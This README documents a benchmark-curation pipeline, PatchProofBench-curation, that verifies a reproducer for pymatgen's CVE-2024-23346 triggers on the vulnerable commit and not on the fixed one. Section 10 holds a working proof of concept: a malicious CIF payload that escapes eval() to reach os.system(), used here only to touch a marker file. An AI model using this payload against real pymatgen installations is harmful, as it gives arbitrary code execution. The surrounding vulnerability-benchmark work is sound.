# PatchProofBench-curation — Minimal README for Current Successful Workflow

This README contains only the commands that have been successfully used so far for the minimal curation flow.

Current validated example:

```text
CVE-2024-23346
CWE-78
Project: pymatgen
Goal: verify that a safe reproducer triggers on the vulnerable commit and does not trigger on the fixed commit.
```

The current scope is intentionally limited:

```text
candidate selection
→ task initialization
→ repository materialization
→ build environment detection
→ Docker build verification
→ safe reproducer registration
→ reproducer verification
```

Advanced proposal-complete steps such as `minimize-witness`, `generate-mutants`, `synthesize-postcondition`, `gold-patch`, `license-check`, `compile-oracle`, and `package-task` are not part of this minimal README yet because we have not validated them in the current run.

---

## 0. Assumed project layout

Run all commands from the root folder of `PatchProofBench-curation`:

```bash
cd ~/source-code/PatchProofBench-curation
source .venv/bin/activate
```

Expected prompt example:

```text
(.venv) root@ubuntu-2:~/source-code/PatchProofBench-curation#
```

---

## 1. Build the Docker runner image

```bash
docker build -t patchproofbench-curation:ubuntu22.04 \
  -f docker/runner.Dockerfile .
```

### What this command does

This builds the Docker image used by `PatchProofBench-curation` to run build and reproducer commands in an isolated Ubuntu 22.04 environment.

For `CVE-2024-23346`, the image must include Python native build dependencies, especially:

```text
python3-dev
build-essential
gcc
g++
python3-pip
python3-venv
```

These are required because `pymatgen` builds Cython/native extensions such as:

```text
pymatgen.util.coord_cython
pymatgen.optimization.linear_assignment
pymatgen.optimization.neighbors
```

### Expected output

The command should finish with something like:

```text
FINISHED
naming to docker.io/library/patchproofbench-curation:ubuntu22.04
```

---

## 2. Verify that the Docker image has Python headers

```bash
docker run --rm patchproofbench-curation:ubuntu22.04 bash -lc \
  'python3 --version && python3 -c "import sysconfig; print(sysconfig.get_paths()[\"include\"])" && ls $(python3 -c "import sysconfig; print(sysconfig.get_paths()[\"include\"])")/Python.h'
```

### What this command does

This checks whether the Docker image contains `Python.h`.

`Python.h` is required for compiling Python C/Cython extensions. Without it, `pymatgen` fails with:

```text
fatal error: Python.h: No such file or directory
```

### Expected output

A successful check looks like:

```text
Python 3.10.12
/usr/include/python3.10
/usr/include/python3.10/Python.h
```

If `Python.h` is missing, update `docker/runner.Dockerfile` to install `python3-dev`, then rebuild the Docker image.

---

## 3. List simple candidates first

```bash
python -m patchproofbench_curation.cli candidates list \
  --ready \
  --smoke-first \
  --limit 20
```

### What this command does

This lists candidate CVEs from the crawler output and sorts easier cases first.

The goal is to start with simple library/CLI/local-input cases before complex service/browser/bot/database cases.

### Expected output

You should see candidates such as:

```text
CVE-2024-23346  CWE-78  ... triage=smoke_test_candidate ... repo=True fix=True poc=True
```

For early testing, prefer:

```text
triage=smoke_test_candidate
```

Avoid for now:

```text
triage=defer_complex
```

because those may need custom runtime stubbing, external services, browser/UI, database, tokens, or complex harnesses.

---

## 4. Initialize the task

```bash
python -m patchproofbench_curation.cli init-task --cve CVE-2024-23346
```

### What this command does

This creates the local curation task folder for the selected CVE.

### Expected output

```text
Initialized task at /root/source-code/PatchProofBench-curation/curation_tasks/CVE-2024-23346
```

### Expected created folder

```text
curation_tasks/CVE-2024-23346/
```

This folder stores candidate metadata, reproducer files, logs, QA output, and future curation artifacts.

---

## 5. Materialize vulnerable and fixed repositories

```bash
python -m patchproofbench_curation.cli auto-materialize \
  --cve CVE-2024-23346
```

### What this command does

This automatically creates the vulnerable and fixed checkouts using evidence from the crawler output.

For `CVE-2024-23346`, the successful run inferred:

```text
repo_url       = https://github.com/materialsproject/pymatgen.git
fixed_ref      = c231cbd3d5147ee920a37b6ee9dd236b376bcf5a
vulnerable_ref = 12ab947261cda104ac87548429c69ce5014bbf02
```

The vulnerable ref was inferred as the first parent of the fixed commit.

### Expected output

The JSON output should include:

```json
{
  "ok": true,
  "cve_id": "CVE-2024-23346",
  "repo_url": "https://github.com/materialsproject/pymatgen.git",
  "fixed_ref": "c231cbd3d5147ee920a37b6ee9dd236b376bcf5a",
  "vulnerable_ref": "12ab947261cda104ac87548429c69ce5014bbf02"
}
```

### Expected created folders

```text
workspaces/CVE-2024-23346/
  repo.git/
  vulnerable/
  fixed/
```

### Important note

The inferred refs are evidence, not final ground truth. A task becomes valid only after build verification and reproducer verification pass.

---

## 6. Detect the build environment

```bash
python -m patchproofbench_curation.cli detect-environment \
  --cve CVE-2024-23346
```

### What this command does

This inspects the vulnerable checkout and detects the language/build system.

For `CVE-2024-23346`, the detected environment is Python with `pip/pytest` style project files.

### Expected output

A successful result should include:

```json
{
  "ok": true,
  "detection": {
    "profile": "python",
    "language": "python",
    "build_systems": ["pip/pytest"],
    "detected_files": [
      "requirements.txt",
      "setup.py",
      "pyproject.toml"
    ],
    "confidence": "high"
  },
  "selected_image": "patchproofbench-curation:ubuntu22.04"
}
```

---

## 7. Set the build and import-test commands

```bash
python -m patchproofbench_curation.cli set-build \
  --cve CVE-2024-23346 \
  --build-command "python3 -m pip install -U pip setuptools wheel cython && python3 -m pip install -r requirements.txt && python3 setup.py build_ext --inplace" \
  --test-command "PYTHONPATH=/workspace python3 -c \"from pymatgen.io.cif import CifParser; print('PPB_IMPORT_OK')\""
```

### What this command does

This stores the build recipe for both vulnerable and fixed versions.

For `pymatgen`, `requirements.txt` alone is not enough. The package must also compile native/Cython extensions with:

```bash
python3 setup.py build_ext --inplace
```

The `test-command` checks that the target module can be imported:

```python
from pymatgen.io.cif import CifParser
```

### Expected output

```text
Updated build/test config for CVE-2024-23346
```

---

## 8. Verify both vulnerable and fixed builds

```bash
python -m patchproofbench_curation.cli verify-build \
  --cve CVE-2024-23346 \
  --variant all
```

### What this command does

This runs the saved build command inside Docker for both:

```text
workspaces/CVE-2024-23346/vulnerable
workspaces/CVE-2024-23346/fixed
```

### Expected output

The JSON output should show:

```json
{
  "results": {
    "vulnerable": {
      "returncode": 0,
      "ok": true
    },
    "fixed": {
      "returncode": 0,
      "ok": true
    }
  },
  "diagnostics": {
    "overall_ok": true
  }
}
```

### What a successful build means

For `CVE-2024-23346`, success means the Docker image and build recipe can compile the required native extensions, including:

```text
pymatgen.optimization.linear_assignment
pymatgen.util.coord_cython
pymatgen.optimization.neighbors
```

---

## 9. Inspect public PoC/advisory evidence

```bash
jq '{
  cve_id,
  benchmark_cwe,
  description,
  poc_refs,
  reproducer_refs,
  advisory_refs,
  issue_refs,
  fix_commits
}' curation_tasks/CVE-2024-23346/candidate/candidate.json
```

### What this command does

This prints the evidence collected by the crawler.

For `CVE-2024-23346`, the useful evidence includes:

```text
GHSA-vgv8-5cpj-qj2f
pymatgen JonesFaithfulTransformation.from_transformation_str()
unsafe eval()
arbitrary code execution through malicious CIF input
```

### Expected output

The JSON should include:

```json
{
  "cve_id": "CVE-2024-23346",
  "benchmark_cwe": "CWE-78",
  "description": "... unsafe eval() ...",
  "advisory_refs": [
    "https://github.com/materialsproject/pymatgen/security/advisories/GHSA-vgv8-5cpj-qj2f"
  ],
  "fix_commits": [
    {
      "commit": "c231cbd3d5147ee920a37b6ee9dd236b376bcf5a"
    }
  ]
}
```

---

## 10. Create the safe reproducer

Create the reproducer file:

```bash
cat > /tmp/reproducer_cve_2024_23346.py <<'PY'
from pathlib import Path
import sys
import tempfile
import traceback

MARKER_TEXT = "PPB_MARKER_REACHED_SINK"
MARKER_FILE = Path("/tmp/pwned")

try:
    MARKER_FILE.unlink()
except FileNotFoundError:
    pass

payload = r'''data_5yOhtAoR
_audit_creation_date            2018-06-08
_audit_creation_method          "PatchProofBench safe marker reproducer"

loop_
_parent_propagation_vector.id
_parent_propagation_vector.kxkykz
k1 [0 0 0]
_space_group_magn.transform_BNS_Pp_abc  'a,b,[d for d in ().__class__.__mro__[1].__getattribute__ ( *[().__class__.__mro__[1]]+["__sub" + "classes__"]) () if d.__name__ == "BuiltinImporter"][0].load_module ("os").system ("touch /tmp/pwned");0,0,0'

_space_group_magn.number_BNS  62.448
_space_group_magn.name_BNS  "P  n'  m  a'  "
'''

try:
    with tempfile.TemporaryDirectory() as td:
        cif_path = Path(td) / "vuln.cif"
        cif_path.write_text(payload)

        from pymatgen.io.cif import CifParser

        print(f"PPB_DEBUG_CIF={cif_path}")
        print(f"PPB_DEBUG_MARKER={MARKER_FILE}")

        parser = CifParser(str(cif_path))
        parser.parse_structures()

except Exception:
    print("PPB_DEBUG_EXCEPTION_BEGIN", file=sys.stderr)
    traceback.print_exc()
    print("PPB_DEBUG_EXCEPTION_END", file=sys.stderr)

if MARKER_FILE.exists():
    print(MARKER_TEXT)
else:
    print("PPB_DEBUG_MARKER_NOT_CREATED")
PY
```

Then check syntax:

```bash
python3 -m py_compile /tmp/reproducer_cve_2024_23346.py
```

### What these commands do

The reproducer creates a malicious CIF input derived from public advisory evidence.

Instead of running a destructive command, it safely executes:

```bash
touch /tmp/pwned
```

If the vulnerable code path is reached, the reproducer prints:

```text
PPB_MARKER_REACHED_SINK
```

### Expected output

`py_compile` should produce no output. No output means the Python file has no syntax error.

---

## 11. Add the reproducer to the task

```bash
python -m patchproofbench_curation.cli add-reproducer \
  --cve CVE-2024-23346 \
  --path /tmp/reproducer_cve_2024_23346.py \
  --command "python3 -m pip install -r requirements.txt && python3 setup.py build_ext --inplace && PYTHONPATH=/workspace python3 /ppb/exploit/raw/reproducer_cve_2024_23346.py" \
  --expected-event "PPB_MARKER_REACHED_SINK"
```

### What this command does

This copies the reproducer into the task folder and saves the command used to run it.

The command does three things inside Docker:

```text
1. Install Python dependencies from requirements.txt.
2. Build pymatgen native/Cython extensions.
3. Run the reproducer from /ppb/exploit/raw/.
```

### Expected output

```text
Added reproducer spec for CVE-2024-23346
```

### Important note

You do not need to manually copy the reproducer into `workspaces/.../vulnerable` or `workspaces/.../fixed`.

The runner mounts the task exploit folder into Docker as:

```text
/ppb/exploit/raw/
```

---

## 12. Verify the reproducer

```bash
python -m patchproofbench_curation.cli verify-reproducer \
  --cve CVE-2024-23346
```

### What this command does

This runs the reproducer twice:

```text
1. Against the vulnerable checkout.
2. Against the fixed checkout.
```

The task passes this stage only if:

```text
vulnerable version triggers the marker
fixed version does not trigger the marker
```

### Expected output

The successful result should be:

```json
{
  "q1_triggering_verification_pass": true,
  "q3_false_positive_audit_pass": true,
  "overall_reproducer_ok": true,
  "interpretation": "PASS: vulnerable triggers and fixed does not trigger."
}
```

### Expected vulnerable log

```bash
cat curation_tasks/CVE-2024-23346/logs/verify_reproducer/vulnerable/reproducer.result.json
```

The vulnerable log should contain:

```text
PPB_DEBUG_MARKER=/tmp/pwned
PPB_MARKER_REACHED_SINK
```

This confirms that the vulnerable version reached the exploit event.

### Expected fixed result

The fixed version should not contain:

```text
PPB_MARKER_REACHED_SINK
```

This confirms that the fixed commit blocks the exploit path.

---

## 13. Optional: inspect reproducer logs

Use these commands only when `verify-reproducer` fails or you want to inspect details.

```bash
cat curation_tasks/CVE-2024-23346/logs/verify_reproducer/vulnerable/reproducer.result.json
cat curation_tasks/CVE-2024-23346/logs/verify_reproducer/vulnerable/reproducer.stderr.log
cat curation_tasks/CVE-2024-23346/logs/verify_reproducer/vulnerable/reproducer.stdout.log
```

### What these commands do

They show the command result, stderr, and stdout for the vulnerable run.

Common useful signals:

```text
PPB_MARKER_REACHED_SINK
ImportError
ModuleNotFoundError
Python.h: No such file or directory
PPB_DEBUG_MARKER_NOT_CREATED
```

---

## 14. Minimal success criteria for the current workflow

For the current minimal workflow, success means:

```text
1. Docker image builds.
2. Docker image has Python.h.
3. Candidate is initialized.
4. Vulnerable and fixed repos are materialized.
5. Environment detection works.
6. Vulnerable and fixed builds pass.
7. Reproducer is added.
8. Reproducer verification passes:
   - Q1 = true
   - Q3 = true
   - overall_reproducer_ok = true
```

At this point, the task is not yet a full proposal-complete benchmark task, but the minimal curation pipeline is working.

---

## 15. What is intentionally not in this README yet

The following commands are proposal-complete or advanced curation steps. They are intentionally not part of this minimal README until they are validated in the current implementation:

```text
minimize-witness
generate-mutants
synthesize-postcondition
gold-patch
assign-difficulty
license-check
compile-oracle
qa
package-task
```

These steps should be documented separately after we test them successfully.
